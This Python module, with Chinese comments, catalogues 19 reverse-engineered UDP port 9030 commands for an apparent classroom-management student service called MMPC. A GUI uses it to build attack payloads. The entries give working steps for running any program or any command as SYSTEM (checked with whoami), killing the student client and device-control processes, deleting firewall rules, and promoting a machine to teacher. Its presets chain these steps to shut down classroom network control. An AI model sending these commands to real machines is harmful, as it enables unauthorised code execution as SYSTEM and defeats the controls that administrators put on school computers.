# -*- coding: utf-8 -*-
"""MMPC UDP 9030 命令目录（19 条，来自静态逆向与现场回归）。

字段: type/desc/risk/fields/replies/warn
fields 为 dict 列表：{"name", "type", "default", "hint", "required"}，
type ∈ str/int/bool/choice（choice 另带 "choices"）；GUI 据此自动生成表单。
"""
from __future__ import annotations

COMMANDS = [
    {
        "type": "desktop-type",
        "desc": "查询本机桌面类型（回包 vdi / non-vdi）",
        "risk": "低",
        "fields": [],
        "replies": True
    },
    {
        "type": "terminal-mac",
        "desc": "查询终端 MAC（回包）",
        "risk": "低",
        "fields": [],
        "replies": True
    },
    {
        "type": "idv-terminal-mac",
        "desc": "查询 IDV 终端标识（回包）",
        "risk": "低",
        "fields": [],
        "replies": True
    },
    {
        "type": "set-teaAndStu-ip",
        "desc": "写入 MMPC 内部 teaIp/stuIp（不改学生端连接目标）",
        "risk": "低",
        "fields": [
            {
                "name": "teaIp",
                "type": "str",
                "default": "10.0.0.1",
                "hint": "教师机 IP",
                "required": True
            },
            {
                "name": "stuIp",
                "type": "str",
                "default": "10.0.0.2",
                "hint": "学生机 IP",
                "required": True
            }
        ],
        "replies": False
    },
    {
        "type": "daemon",
        "desc": "开启学生端守护（恢复项：重新拉起并保护 Student.exe）",
        "risk": "低",
        "fields": [],
        "replies": False
    },
    {
        "type": "npd-auto",
        "desc": "启动并保护 DeviceControl（应出现 DeviceControl_x64.exe）",
        "risk": "中",
        "fields": [],
        "replies": False
    },
    {
        "type": "start-lissNet",
        "desc": "启动 LISSNetInfoSniffer.exe（ip/mac/filepath 直接拼进命令行）",
        "warn": "实测：64 位系统会去找 x64\\LISSNetInfoSniffer.exe，但安装包只带 x86\\ 版本，MMPC 日志报 CreateProcess failed. error code = 2（文件不存在）。",
        "risk": "中",
        "fields": [
            {
                "name": "ip",
                "type": "str",
                "default": "10.0.0.2",
                "hint": "嗅探目标 IP",
                "required": True
            },
            {
                "name": "mac",
                "type": "str",
                "default": "AA-BB-CC-DD-EE-FF",
                "hint": "MAC",
                "required": False
            },
            {
                "name": "filepath",
                "type": "str",
                "default": "C:\\oe_lissnet.txt",
                "hint": "输出文件路径",
                "required": False
            }
        ],
        "replies": False
    },
    {
        "type": "start-multiclient",
        "desc": "按已存 teaIp/stuIp 启动 MultiClient（仅 winlogon 模式生效）",
        "risk": "中",
        "fields": [],
        "replies": False
    },
    {
        "type": "kill-deviceControl",
        "desc": "终止 DeviceControl（先解内核驱动保护）",
        "risk": "中",
        "fields": [],
        "replies": False
    },
    {
        "type": "quit-daemon",
        "desc": "关闭学生端守护（配合 kill-student 才能真正退出）",
        "risk": "中",
        "fields": [],
        "replies": False
    },
    {
        "type": "vdi",
        "desc": "VDI/KVM 会话控制（需 assist + desktop 两个字段）",
        "risk": "中",
        "fields": [
            {
                "name": "assist",
                "type": "choice",
                "default": "1",
                "hint": "assist 值",
                "choices": ["0", "1"],
                "required": True
            },
            {
                "name": "desktop",
                "type": "choice",
                "default": "1",
                "hint": "desktop 值",
                "choices": ["0", "1"],
                "required": True
            }
        ],
        "replies": False
    },
    {
        "type": "regedit-broadcast",
        "desc": "写 HKLM\\SOFTWARE\\OCloud\\Broadcasting（REG_DWORD）",
        "risk": "高",
        "fields": [
            {
                "name": "broadcast",
                "type": "int",
                "default": 1,
                "hint": "数值（0/1）",
                "required": True
            }
        ],
        "replies": False
    },
    {
        "type": "multi-config",
        "desc": "以登录用户身份启动任意程序（RCE，winsta0\\default）",
        "risk": "高",
        "fields": [
            {
                "name": "exePath",
                "type": "str",
                "default": "C:\\Windows\\System32\\calc.exe",
                "hint": "可执行文件完整路径",
                "required": True
            }
        ],
        "replies": False
    },
    {
        "type": "uninstall",
        "desc": "批量删除 MMC_ 前缀防火墙规则（破坏性，测后需还原）",
        "risk": "高",
        "fields": [],
        "replies": False
    },
    {
        "type": "set-time",
        "desc": "修改系统时间（SetLocalTime，SYSTEM）",
        "warn": "实测无效：6 种格式（含 / 分隔 8 段）都没改变系统时间。静态推断该分支把 type 字符串当成 time 传入，或 SetLocalTime 因权限静默失败。不要依赖此命令。",
        "risk": "高",
        "fields": [
            {
                "name": "time",
                "type": "str",
                "default": "2026/11/16/0/00/53/52/0",
                "hint": "静态期望格式：年/月/日/星期/时/分/秒/毫秒（实测仍可能无效）",
                "required": True
            }
        ],
        "replies": False
    },
    {
        "type": "kill-student",
        "desc": "终止 Student.exe（先解内核驱动保护；守护开启时会被拉回）",
        "risk": "高",
        "fields": [],
        "replies": False
    },
    {
        "type": "start-teacher",
        "desc": "写 TeaSide.ini Flag=1 并启动 Teacher.exe（角色持久化）",
        "warn": "实测生效：Teacher.exe 被拉起，TeaSide.ini 变为 [TeaSide] Flag=1；重启 MMPC 后该机变教师端。",
        "risk": "高",
        "fields": [],
        "replies": False
    },
    {
        "type": "quit",
        "desc": "停止 MMPC 自身 io_context（9030 全部命令失效，直到重启服务）",
        "warn": "实测生效：之后 9030 无回包，recvfrom 返回 WSAECONNRESET(10054)。恢复只能 Restart-Service MMPC。",
        "risk": "高",
        "fields": [],
        "replies": False
    },
    {
        "type": "killallproc",
        "desc": "把 cmd3 写入 kill3.bat 并以 SYSTEM 执行（任意命令执行）",
        "warn": "实测生效：marker 内 whoami = nt authority\\system；kill3.bat 落在安装目录；Win10+ 上 cmd1/kill1.bat 无效。",
        "risk": "极高",
        "fields": [
            {
                "name": "cmd3",
                "type": "str",
                "default": "echo OK> C:\\oe_test_9030.txt & whoami>> C:\\oe_test_9030.txt",
                "hint": "cmd3（Win10+ 生效）",
                "required": True
            },
            {
                "name": "cmd1",
                "type": "str",
                "default": "",
                "hint": "cmd1（仅 Win7/8 生效，可留空）",
                "required": False
            }
        ],
        "replies": False
    }
]

CMD_BY_TYPE = {c["type"]: c for c in COMMANDS}


def get(type_name):
    return CMD_BY_TYPE.get(type_name)


# --------------------------------------------------------------------------
# 预设组合（迁移自原 mmpc9030_gui.py，外加“停止网络管控”）
# steps 中除 type 外的键会作为命令字段传给 build_payload。
# risk 为组合整体风险；confirm 为 GUI 二次确认文本。
# --------------------------------------------------------------------------
PRESETS = [
    dict(
        key="probe",
        name="安全探测组合",
        desc="desktop-type / terminal-mac / idv-terminal-mac",
        risk="低",
        gap=0.25,
        steps=[{"type": "desktop-type"},
               {"type": "terminal-mac"},
               {"type": "idv-terminal-mac"}],
    ),
    dict(
        key="exit-student",
        name="让学生端退出",
        desc="quit-daemon（关闭守护）→ kill-student（终止 Student.exe）",
        risk="高",
        gap=0.6,
        confirm="将依次发送：\n  1) quit-daemon（关闭守护）\n"
                "  2) kill-student（终止 Student.exe）\n\n"
                "恢复方式：发送 daemon，或重启目标机 MMPC 服务。\n确定执行？",
        steps=[{"type": "quit-daemon"}, {"type": "kill-student"}],
    ),
    dict(
        key="restore",
        name="恢复守护",
        desc="daemon（重新拉起并保护 Student.exe）",
        risk="中",
        gap=0.25,
        steps=[{"type": "daemon"}],
    ),
    dict(
        key="verify-system",
        name="SYSTEM 验证(marker)",
        desc="killallproc 写入 C:\\oe_test_9030.txt（whoami/ver）",
        risk="极高",
        gap=0.25,
        confirm="将把下列命令写入目标机安装目录的 kill3.bat 并以 SYSTEM 执行：\n\n"
                "echo OK> C:\\oe_test_9030.txt & whoami>> C:\\oe_test_9030.txt & "
                "ver>> C:\\oe_test_9030.txt\n\n"
                "验证方法：在目标机查看 C:\\oe_test_9030.txt\n\n确定发送？",
        steps=[{"type": "killallproc",
                "cmd3": "echo OK> C:\\oe_test_9030.txt & "
                        "whoami>> C:\\oe_test_9030.txt & "
                        "ver>> C:\\oe_test_9030.txt"}],
    ),
    dict(
        key="stop-net-control",
        name="停止网络管控",
        desc="quit-daemon → kill-deviceControl → killallproc(sc stop oenetlimit)",
        risk="高",
        gap=0.8,
        confirm="将依次发送：\n"
                "  1) quit-daemon（关闭学生端守护/保护）\n"
                "  2) kill-deviceControl（终止 DeviceControl）\n"
                "  3) killallproc: sc stop oenetlimit（SYSTEM 执行）\n\n"
                "恢复：发送 daemon 恢复守护；sc start oenetlimit 或重启目标机恢复网络管控。\n"
                "确定执行？",
        steps=[{"type": "quit-daemon"},
               {"type": "kill-deviceControl"},
               {"type": "killallproc", "cmd3": "sc stop oenetlimit"}],
    ),
]

PRESET_BY_KEY = {p["key"]: p for p in PRESETS}


def preset(key):
    return PRESET_BY_KEY.get(key)
